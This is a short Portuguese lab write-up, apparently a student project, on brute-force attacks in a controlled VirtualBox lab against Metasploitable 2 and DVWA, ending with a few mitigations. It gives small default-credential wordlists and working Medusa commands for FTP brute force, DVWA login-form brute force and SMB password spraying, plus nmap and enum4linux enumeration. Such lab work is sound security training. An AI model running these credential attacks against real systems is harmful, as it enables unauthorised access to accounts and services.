Este projeto demonstra como realizar ataques de força bruta em ambiente controlado usando Kali Linux, Medusa, Metasploitable 2 e DVWA.

1. Ambiente Utilizado

Kali Linux (atacante)

Metasploitable 2 (alvo FTP e SMB)

DVWA (teste em formulário web)

Rede: Host-Only no VirtualBox

Para verificar os IPs:

ip a
ifconfig

2. Wordlists usadas

users.txt

msfadmin
user
root


senhas.txt

123456
msfadmin
password
toor

3. Ataque FTP com Medusa

Verificando serviço:

nmap -p 21 192.168.56.101


Ataque:

medusa -h 192.168.56.101 -U users.txt -P senhas.txt -M ftp

4. Ataque DVWA (formulário web)

Acessando:

http://192.168.56.105/dvwa


Ataque:

medusa -h 192.168.56.105 -u admin -P senhas.txt -M web-form -m FORM:"/dvwa/login.php":"username=^USER^&password=^PASS^&Login=Login"

5. Password Spraying em SMB

Enumeração:

enum4linux 192.168.56.101


Ataque:

medusa -h 192.168.56.101 -U users.txt -p 123456 -M smbnt

6. Medidas de Mitigação

Usar senhas fortes

Limitar tentativas de login

Substituir FTP por SFTP

Monitorar logs
